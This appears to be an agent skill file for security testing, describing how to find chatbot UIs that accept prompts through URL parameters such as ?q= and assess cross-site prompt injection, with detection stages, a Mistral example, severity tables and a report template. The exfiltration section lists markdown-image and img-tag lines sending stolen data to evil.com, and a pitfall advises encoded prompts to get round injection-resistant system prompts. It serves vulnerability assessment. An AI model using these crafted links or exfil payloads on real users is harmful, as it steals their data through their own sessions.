---
name: url-prompt-injection
description: Detect ?q= and similar URL parameters that pre-fill or auto-submit prompts in chatbot/agent UIs. Cross-site prompt injection via crafted links. Use when target has an AI chatbot, assistant, or agent with a web UI.
---

# URL Prompt Injection

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

AI chatbot and agent UIs that accept prompts via URL query parameters (`?q=`, `?prompt=`, `?message=`) create a cross-site prompt injection surface. An attacker crafts a link that pre-fills or auto-submits a prompt in the victim's authenticated session, inheriting their data, tools, and permissions.

## When to Use

- Target has an AI chatbot, copilot, or agent web UI
- Reviewing JS source for chatbot/assistant features
- Static analysis matches show `searchParams`, `URLSearchParams`, or query parsing near chat/message handlers
- Any SPA with a conversational AI component

## Impact Model

```
Pre-fill only (user must hit enter)     → Low (social engineering required)
Auto-submit on load                     → Medium-High (no interaction beyond click)
Auto-submit + tool access               → High (agent acts on attacker prompt with victim's permissions)
Auto-submit + tool access + exfil sink  → Critical (data theft via crafted prompt)
```

## 1. Detect in JS Source

Run these stages in order. Each narrows the candidate set.

### Stage 1: Find internal navigation to chat with query params

The fastest signal. Internal code that pushes to a chat route with a query param reveals the exact param name, even when the consumer is abstracted.

**Source inspection:** Find navigation expressions that construct a chat URL with query parameters, including router `push`, link `href`, and `navigate`. Record the exact parameter names and call sites.

**Real hit (Mistral chat.mistral.ai):** `ep.push('/chat?q=${e}&integrations=${t.id}')` in connections page — confirms `q` is the param name.

**False positive filter:** Next.js image optimization also uses `?q=` for quality: `${e.path}?url=${...}&w=${r}&q=${a}`. Ignore hits inside image loader functions (`__next_image`, `loader`, containing `&w=` and `&url=`).

### Stage 2: Find URL param consumption anchored to searchParams

**Source inspection:** Find `searchParams.get` or `URLSearchParams` reads for names such as `q`, `query`, `prompt`, `message`, `msg`, `ask`, `input`, `text`, `chat`, `instruction`, and `prefill`. Follow aliases to confirm the receiver is URL state.

**False positive to avoid:** `e.get("text")` in clipboard/paste handlers (Monaco editor, CodeMirror). Always verify the object is `searchParams` or `URLSearchParams`, not a DataTransfer or Map.

### Stage 3: Find nuqs/useQueryStates param declarations

Modern Next.js apps use nuqs for type-safe URL state. The param schema is a JS object passed to `useQueryStates()`.

**Source inspection:** Read `useQueryStates` declarations and their schemas. Trace keys such as `model`, `message`, `q`, `prompt`, `query`, and `integration` into component state.

**Real hit (Mistral):** `useQueryStates(G.V)` destructures `{ model, library, doc, project, error, integration_id, integrations }` — the `q` param flows through this or through the `initialMessage` prop.

### Stage 4: Find component prop flow from URL to chat

The URL param often flows through props, not direct reads. Search for props that bridge URL state to chat submission.

**Source inspection:** Trace `initialMessage`, `initialPrompt`, `prefillMessage`, `defaultMessage`, and `startMessage` props back to their URL-derived source and forward to submission.

**Real hit (Mistral):** `initialMessage: r` is a prop to the chat component. Traced to `[eV, eN] = useState(r ?? null)` — the URL param becomes component state rendered as a chat message.

### Stage 5: Find auto-submit wiring

The critical severity escalator. Does the URL-sourced message auto-send?

**Source inspection:** Follow `useEffect` and initialization handlers involving `initialMessage`, `prefill`, `autoSubmit`, `submitOnLoad`, or `sendOnMount`. Determine whether the effect submits a message or only displays text.

**Behavioral test (definitive):** Open the URL with a canary prompt in a browser and check if the agent responds without user interaction.

## 2. Confirm the Parameter

Open `https://TARGET/chat?q=CANARY_TEST_12345` in a controlled browser session. Observe whether the marker appears only in the input field or is submitted and processed without interaction.

Use the agent-exposed browser to observe SPA behavior; retrieving HTML alone does not run the client-side parameter consumer.

## 3. Assess Exploitability

### Key questions (in order of severity escalation):

1. **Does the prompt auto-submit?** Distinguish automatic action from prefill requiring user confirmation; assess impact using the actual interaction and permissions.
2. **What can the agent access?** User data, files, APIs, tools, integrations?
3. **Can the response exfiltrate data?** Markdown image rendering, tool-based outbound, redirect?
4. **Is there a CSRF token or origin check on submission?** If yes, bypass required.

### Exfil channels from injected prompts:

```
Markdown image:    ![](https://evil.com/?d=STOLEN_DATA)
Tool/function:     Agent calls external API with user data
Redirect:          Agent generates link containing sensitive data
Rendered HTML:     <img src="https://evil.com/?d=...">
Artifact/canvas:   Agent writes data to exportable artifact
```

## 4. PoC Template

```
Title: Cross-Site Prompt Injection via URL Parameter in [Target] AI Chat

URL: https://TARGET/chat?q=URL_ENCODED_MALICIOUS_PROMPT

Steps:
1. Attacker crafts URL with malicious prompt in ?q= parameter
2. Victim clicks link (phishing, social engineering, embedded in page)
3. Victim's authenticated chat session [pre-fills / auto-submits] the prompt
4. Agent executes prompt with victim's [data/tools/permissions]
5. [Describe exfil or impact]

Impact: [Specific CIA impact based on agent capabilities]
```

## Severity Calibration

The levels below are prioritization examples. URL-driven prefill and even auto-submit may be intended features. A finding requires an unintended trust-boundary crossing and demonstrated access or action; capability availability alone does not establish impact.

| Behavior | Tools/Data | Exfil | Severity |
|----------|-----------|-------|----------|
| Pre-fill only | None | N/A | Informational |
| Pre-fill only | Yes | N/A | Low |
| Auto-submit | None | No | Low |
| Auto-submit | Read user data | No | Medium |
| Auto-submit | Read user data | Yes | High |
| Auto-submit | Write/act (send email, modify) | Yes | Critical |

## Known False Positives

- **Next.js image optimization** —� `?q=` used for image quality parameter (`?url=...&w=...&q=75`). Filter: contains `&w=` and `&url=` in same string.
- **Generic `.get("text")`** — clipboard/DataTransfer APIs use `.get("text")` for paste handling (Monaco, CodeMirror). Filter: verify object is `searchParams` or `URLSearchParams`.
- **Search/filter params** — `?q=` on search pages is not prompt injection. Only flag when the consumer is a chat/agent/LLM component.
- **`handleInitialized`** — Editor lifecycle method, not chat initialization.

## Common Pitfalls

- **Pre-fill is not auto-submit**: Most implementations only pre-fill. Verify execution.
- **SPA rendering**: The param is consumed by client-side JS, not server-rendered. an HTTP response alone does not show the behavior — inspect it in the browser.
- **CSP blocks exfil**: Even with auto-submit, CSP `img-src` or `connect-src` may block outbound data channels. Check CSP first.
- **Prompt injection defenses**: Some agents have system prompts that resist instruction override. Test with indirect/encoded prompts.
- **Session-bound**: The prompt executes in the clicker's session. No session = no data = no impact.

## Related Skills

- `data-exfil` — exfiltration techniques once prompt injection achieves execution
- `dom-vulnerability-detection` — broader client-side source-to-sink analysis
- `dom-vulnerability-static-analysis` — static code analysis for DOM-based vulnerabilities
- `cspt-xss` — client-side path traversal via URL params (related URL-to-sink pattern)
